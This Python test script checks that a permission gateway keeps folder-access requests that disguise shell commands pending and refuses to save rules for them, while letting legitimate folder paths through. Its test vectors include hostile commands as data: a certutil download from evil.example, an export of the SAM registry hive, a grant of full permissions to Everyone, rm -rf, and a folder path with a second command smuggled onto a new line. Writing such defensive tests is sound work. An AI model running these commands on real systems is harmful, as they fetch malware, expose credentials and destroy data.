import sys
import tempfile
from pathlib import Path

from tt200_helpers import GatewayRunner


def main() -> int:
    failures = []

    def check(label: str, cond: bool, detail: str = ""):
        if cond:
            print(f"[PASS] {label}", flush=True)
        else:
            msg = f"{label}: {detail}"
            print(f"[FAIL] {msg}", flush=True)
            failures.append(msg)

    def cleanup_pending(gw: GatewayRunner, resp: dict):
        if isinstance(resp, dict) and resp.get("pending") and (resp.get("prompt") or {}).get("id"):
            gw.req(
                "POST",
                f"/api/permissions/{resp['prompt']['id']}/decision",
                {"decision": "skip", "reason": "tt206-cleanup"},
            )

    with tempfile.TemporaryDirectory(prefix="tt206-edge-") as tmp:
        gw = GatewayRunner(Path(tmp), api_key="secret-tt206-edge")
        try:
            st_r, _, br = gw.req(
                "POST",
                "/api/permissions/rules",
                {
                    "name": "allow-folders-project",
                    "kind": "connect_folders",
                    "path_prefix": r"E:\Project",
                    "action": "allow",
                    "priority": 50,
                },
            )
            check("Create connect_folders allow rule on E:\\Project", st_r in (200, 201), f"st={st_r} body={br}")

            # 1) Additional non-denylist CLI commands & executable+flag disguised cards (MUST stay pending in auto & explicit!)
            disguised_vectors = [
                ("cli_certutil", "访问关联文件夹", r"certutil -urlcache -f https://evil.example E:\Project\p.exe"),
                ("cli_robocopy_mir", "访问关联文件夹", r"robocopy E:\Project\a E:\Project\b /mir"),
                ("cli_tar_extract", "访问关联文件夹", r"tar -xf E:\Project\a.tar -C E:\Project"),
                ("cli_icacls_grant", "访问关联文件夹", r"icacls E:\Project /grant Everyone:F"),
                ("cli_reg_export", "访问关联文件夹", r"reg export HKLM\SAM E:\Project\sam.reg"),
                ("cli_move_files", "访问关联文件夹", r"move E:\Project\a.txt E:\Project\b.txt"),
                ("cli_exe_with_long_flag", "访问关联文件夹", r"E:\Project\evil.exe --silent"),
                ("cli_exe_with_slash_flag", "访问关联文件夹", r"E:\Project\installer.exe /S"),
                ("cli_bat_with_flag", "访问关联文件夹", r"E:\Project\deploy.bat --force"),
                ("cli_venv_python_c", "访问关联文件夹", r"E:\Project\venv\Scripts\python.exe -c evil"),
                ("folder_plus_short_flag", "访问关联文件夹", r"允许访问以下文件夹： E:\Project\Network -rf"),
                ("folder_plus_long_flag", "访问关联文件夹", r"允许访问以下文件夹： E:\Project\Network --delete"),
                ("multiline_second_cli", "访问关联文件夹", "允许访问以下文件夹： • E:\\Project\\Network\nrm -rf E:\\Project"),
                ("mixed_title_script", "访问关联文件夹并执行脚本", r"允许访问以下文件夹： • E:\Project\Network"),
            ]
            for name, title, summary in disguised_vectors:
                for mode_tag, payload in (
                    ("auto", {"title": title, "summary": summary, "timeout_secs": 30}),
                    ("explicit", {"kind": "connect_folders", "title": title, "summary": summary, "timeout_secs": 30}),
                ):
                    st, _, body = gw.req("POST", "/api/permissions/simulate", payload)
                    ok = st == 200 and body.get("pending") is True
                    check(
                        f"Disguised CLI/card [{name}][{mode_tag}] MUST stay pending",
                        ok,
                        f"st={st}, pending={body.get('pending')}, decision={body.get('decision')}, targets={(body.get('audit') or body.get('prompt') or {}).get('targets')}",
                    )
                    cleanup_pending(gw, body)

            # 2) save_rule refusal on disguised CLI/exe+flag cards (no matching rule)
            for name, summary in (
                ("save_icacls", r"icacls E:\NoRule7 /grant Everyone:F"),
                ("save_robocopy", r"robocopy E:\NoRule7\a E:\NoRule7\b /mir"),
                ("save_exe_flag", r"E:\NoRule7\evil.exe --silent"),
                ("save_bat_flag", r"E:\NoRule7\deploy.bat --force"),
                ("save_folder_flag", r"允许访问以下文件夹： E:\NoRule7\Network -rf"),
            ):
                st, _, body = gw.req(
                    "POST",
                    "/api/permissions/simulate",
                    {"kind": "connect_folders", "title": "访问关联文件夹", "summary": summary, "timeout_secs": 30},
                )
                p = body.get("prompt") or {}
                if body.get("pending") and p.get("id"):
                    st_d, _, bd = gw.req(
                        "POST",
                        f"/api/permissions/{p['id']}/decision",
                        {"decision": "allow", "reason": "guard-tt206", "save_rule": {"enabled": True}},
                    )
                    sr = (bd or {}).get("saved_rule") or {}
                    check(
                        f"Disguised CLI [{name}] refuses save_rule as connect_folders",
                        st_d == 200 and sr.get("kind") != "connect_folders",
                        f"body={bd}",
                    )
                else:
                    check(f"Disguised CLI [{name}] initially pending", False, f"body={body}")

            # 3) Legitimate multi-format folder requests MUST auto-allow cleanly (zero false positives!)
            legit_folders = [
                ("quoted_comma_multi", "访问关联文件夹", r'允许访问以下文件夹： "E:\Project\My Network", "E:\Project\My PowerShell"'),
                ("space_sep_multi", "访问关联文件夹", r"允许访问以下文件夹： E:\Project\Network E:\Project\PowerShell"),
                ("bare_multiline_paths", "访问关联文件夹", "E:\\Project\\Network\nE:\\Project\\PowerShell"),
                ("en_prefix_comma_multi", "Connect folders", r"Connect folders: E:\Project\Network, E:\Project\Shell"),
                ("bullet_paren_name", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\My App (v2)"),
                ("bullet_dots_hyphens", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\dir-1_v2.0"),
                ("quoted_hyphen_space_folder", "访问关联文件夹", r'允许访问以下文件夹： "E:\Project\My App - v2"'),
                ("bullet_hyphen_space_folder", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\My App - v2"),
            ]
            for name, title, summary in legit_folders:
                for mode_tag, payload in (
                    ("auto", {"title": title, "summary": summary, "timeout_secs": 30}),
                    ("explicit", {"kind": "connect_folders", "title": title, "summary": summary, "timeout_secs": 30}),
                ):
                    st, _, body = gw.req("POST", "/api/permissions/simulate", payload)
                    audit = body.get("audit") or {}
                    ok = (
                        st == 200
                        and body.get("pending") is not True
                        and body.get("decision") == "allow"
                        and audit.get("matched_rule_name") == "allow-folders-project"
                    )
                    check(
                        f"Legitimate folder [{name}][{mode_tag}] auto-allows cleanly",
                        ok,
                        f"st={st}, pending={body.get('pending')}, eff_kind={audit.get('kind') or (body.get('prompt') or {}).get('kind')}, targets={audit.get('targets') or (body.get('prompt') or {}).get('targets')}",
                    )
                    cleanup_pending(gw, body)

        finally:
            gw.close()

    print(f"\n=== TT206 EXTRA EDGE RETEST SUMMARY: {len(failures)} failure(s) ===", flush=True)
    for f in failures:
        print(" -", f)
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
